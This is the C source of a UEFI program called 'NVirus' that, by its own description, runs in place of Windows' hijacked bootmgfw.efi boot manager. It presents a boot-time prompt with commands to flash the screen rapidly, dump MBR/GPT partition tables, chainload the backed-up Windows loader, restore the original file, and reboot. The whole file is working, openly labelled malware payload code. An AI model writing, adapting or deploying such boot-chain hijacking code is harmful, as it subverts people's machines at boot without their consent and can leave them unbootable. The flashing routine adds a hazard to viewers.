// NVirus UEFI CLI - hijacks \EFI\Microsoft\Boot\bootmgfw.efi, keeps a backup.
#include <efi.h>
#include <efilib.h>

#define BAKDIR  L"\\EFI\\NVirus"
#define BAK     L"\\EFI\\NVirus\\bootmgfw.bak"
#define TARGET  L"\\EFI\\Microsoft\\Boot\\bootmgfw.efi"

static EFI_HANDLE        gImage = NULL;
static EFI_FILE_HANDLE   Root = NULL;

static EFI_GUID FileInfoId = { 0x09576E92, 0x6D3F, 0x11D2,
    { 0x8E, 0x39, 0x00, 0xA0, 0xC9, 0x69, 0x72, 0x3B } };

static void P(CHAR16* s) { ST->ConOut->OutputString(ST->ConOut, s); }
static void NL(void)     { P(L"\r\n"); }

static CHAR16 Up(CHAR16 c)
{
    return (c >= L'a' && c <= L'z') ? (CHAR16)(c - 32) : c;
}

static EFI_STATUS OpenRoot(void)
{
    EFI_LOADED_IMAGE* li; EFI_SIMPLE_FILE_SYSTEM_PROTOCOL* fs; EFI_STATUS s;
    s = BS->HandleProtocol(gImage, &LoadedImageProtocol, (void**)&li);
    if (EFI_ERROR(s)) return s;
    s = BS->HandleProtocol(li->DeviceHandle, &FileSystemProtocol, (void**)&fs);
    if (EFI_ERROR(s)) return s;
    return fs->OpenVolume(fs, &Root);
}

static EFI_STATUS CopyFile(CHAR16* src, CHAR16* dst)
{
    EFI_FILE_HANDLE a, b; EFI_STATUS s; UINT8 buf[8192]; UINTN n, w;
    UINT8 fib[512]; UINTN fis = sizeof fib;
    EFI_FILE_INFO* fi = (EFI_FILE_INFO*)fib;

    s = Root->Open(Root, &a, src, EFI_FILE_MODE_READ, 0);
    if (EFI_ERROR(s)) return s;
    s = Root->Open(Root, &b, dst,
                   EFI_FILE_MODE_READ|EFI_FILE_MODE_WRITE|EFI_FILE_MODE_CREATE, 0);
    if (EFI_ERROR(s)) { a->Close(a); return s; }

    fi->Size = 0;
    b->SetInfo(b, &FileInfoId, fis, fi);

    for (;;) {
        n = sizeof buf;
        s = a->Read(a, &n, buf);
        if (EFI_ERROR(s) || n == 0) break;
        w = n;
        s = b->Write(b, &w, buf);
        if (EFI_ERROR(s)) break;
    }
    b->Close(b); a->Close(a);
    return EFI_SUCCESS;
}

static EFI_INPUT_KEY GetKey(void)
{
    EFI_INPUT_KEY k; UINTN i;
    for (;;) {
        BS->WaitForEvent(1, &ST->ConIn->WaitForKey, &i);
        if (!EFI_ERROR(ST->ConIn->ReadKeyStroke(ST->ConIn, &k)) && k.ScanCode == 0)
            return k;
    }
}

static void ReadLine(CHAR16* buf, UINTN cap)
{
    UINTN len = 0; EFI_INPUT_KEY k; CHAR16 t[2];
    for (;;) {
        k = GetKey();
        if (k.UnicodeChar == CHAR_CARRIAGE_RETURN) break;
        if (k.UnicodeChar == CHAR_BACKSPACE && len) {
            len--; P(L"\b \b"); continue;
        }
        if (k.UnicodeChar < 0x20 || len >= cap - 1) continue;
        buf[len++] = k.UnicodeChar;
        t[0] = k.UnicodeChar; t[1] = 0; P(t);
    }
    buf[len] = 0; NL();
}

static void Cls(void)
{
    ST->ConOut->SetAttribute(ST->ConOut, EFI_LIGHTGRAY|EFI_BACKGROUND_BLACK);
    ST->ConOut->ClearScreen(ST->ConOut);
}

static void Eyes(void)
{
    UINT8 a = 0x1E;
    EFI_INPUT_KEY k;
    P(L"Flashing. Any key to stop.\r\n");
    for (;;) {
        ST->ConOut->SetAttribute(ST->ConOut, a);
        ST->ConOut->ClearScreen(ST->ConOut);
        ST->ConOut->SetCursorPosition(ST->ConOut, 24, 11);
        P(L"  (o) (o)   N V I R U S   (o) (o)  ");
        a += 2; if (a > 0x7F) a = 0x1E;
        BS->Stall(33000);
        if (!EFI_ERROR(ST->ConIn->ReadKeyStroke(ST->ConIn, &k))) {
            ST->ConIn->Reset(ST->ConIn, FALSE);
            Cls(); return;
        }
    }
}

static void Part(void)
{
    EFI_BLOCK_IO* bio; EFI_DISK_IO* dio; EFI_LOADED_IMAGE* li;
    UINT8 hdr[512], ent[128 * 8]; UINTN i;

    if (EFI_ERROR(BS->HandleProtocol(gImage, &LoadedImageProtocol, (void**)&li))) return;
    if (EFI_ERROR(BS->HandleProtocol(li->DeviceHandle, &DiskIoProtocol, (void**)&dio))) {
        P(L"no disk io\r\n"); return;
    }
    if (EFI_ERROR(BS->HandleProtocol(li->DeviceHandle, &BlockIoProtocol, (void**)&bio))) {
        P(L"no block io\r\n"); return;
    }
    if (!bio->Media) { P(L"no media\r\n"); return; }

    P(L"PMBR entries:\r\n");
    dio->ReadDisk(dio, bio->Media->MediaId, 0, 512, hdr);
    for (i = 0x1BE; i < 0x1FE; i += 16)
        Print(L"  type %02x start %x size %x\r\n",
              hdr[i + 4],
              *(UINT32*)(hdr + i + 8),
              *(UINT32*)(hdr + i + 12));

    if (hdr[0x1BE + 4] != 0xEE) { P(L"no GPT\r\n"); return; }
    dio->ReadDisk(dio, bio->Media->MediaId, 512, 512, hdr);
    if (CompareMem(hdr, "EFI PART", 8)) { P(L"bad GPT header\r\n"); return; }

    Print(L"GPT entries @LBA %ld\r\n", *(UINT64*)(hdr + 72));
    dio->ReadDisk(dio, bio->Media->MediaId, *(UINT64*)(hdr + 72) * 512,
                  sizeof ent, ent);
    for (i = 0; i < 8; i++)
        Print(L"  %02d %g\r\n", i, (EFI_GUID*)(ent + i * 128));
}

static void Boot(void)
{
    EFI_DEVICE_PATH* dp; EFI_HANDLE h; CHAR16* args = NULL;
    P(L"Chainloading backup bootmgfw...\r\n");
    dp = FileDevicePath(gImage, BAK);
    if (!dp) { P(L"no device path\r\n"); return; }
    if (EFI_ERROR(BS->LoadImage(FALSE, gImage, dp, NULL, 0, &h))) {
        P(L"LoadImage failed\r\n"); return;
    }
    BS->StartImage(h, NULL, &args);
}

int efi_main(EFI_HANDLE ih, EFI_SYSTEM_TABLE* st)
{
    CHAR16 line[128], up[128]; UINTN i;

    InitializeLib(ih, st);
    gImage = ih;

    if (EFI_ERROR(OpenRoot())) { P(L"no ESP\r\n"); return 1; }
    ST->ConIn->Reset(ST->ConIn, FALSE);
    Cls();
    P(L"NVirus UEFI CLI  v1.0\r\n");
    P(L"bootmgfw.efi hijacked. BOOT chains Windows, RESTORE puts it back.\r\n\r\n");

    for (;;) {
        P(L"NV> ");
        ReadLine(line, 128);
        for (i = 0; line[i]; i++) up[i] = Up(line[i]);
        up[i] = 0;

        if (!StrCmp(up, L"HELP")) {
            P(L"HELP CLS VER TIME PART EYES BOOT RESTORE REBOOT OFF\r\n");
        } else if (!StrCmp(up, L"CLS")) {
            Cls();
        } else if (!StrCmp(up, L"VER")) {
            P(L"NVirus 1.0 - GDI/MBR/GPT payload\r\n");
        } else if (!StrCmp(up, L"TIME")) {
            EFI_TIME t; RT->GetTime(&t, NULL);
            Print(L"%04d-%02d-%02d %02d:%02d:%02d UTC\r\n",
                  t.Year, t.Month, t.Day, t.Hour, t.Minute, t.Second);
        } else if (!StrCmp(up, L"PART")) {
            Part();
        } else if (!StrCmp(up, L"EYES")) {
            Eyes();
        } else if (!StrCmp(up, L"BOOT")) {
            Boot();
        } else if (!StrCmp(up, L"RESTORE")) {
            if (EFI_ERROR(CopyFile(BAK, TARGET))) P(L"restore failed\r\n");
            else P(L"bootmgfw.efi restored\r\n");
        } else if (!StrCmp(up, L"REBOOT")) {
            RT->ResetSystem(EfiResetCold, EFI_SUCCESS, 0, NULL);
        } else if (!StrCmp(up, L"OFF")) {
            RT->ResetSystem(EfiResetShutdown, EFI_SUCCESS, 0, NULL);
        } else if (up[0]) {
            P(L"Unknown command.\r\n");
        }
    }
}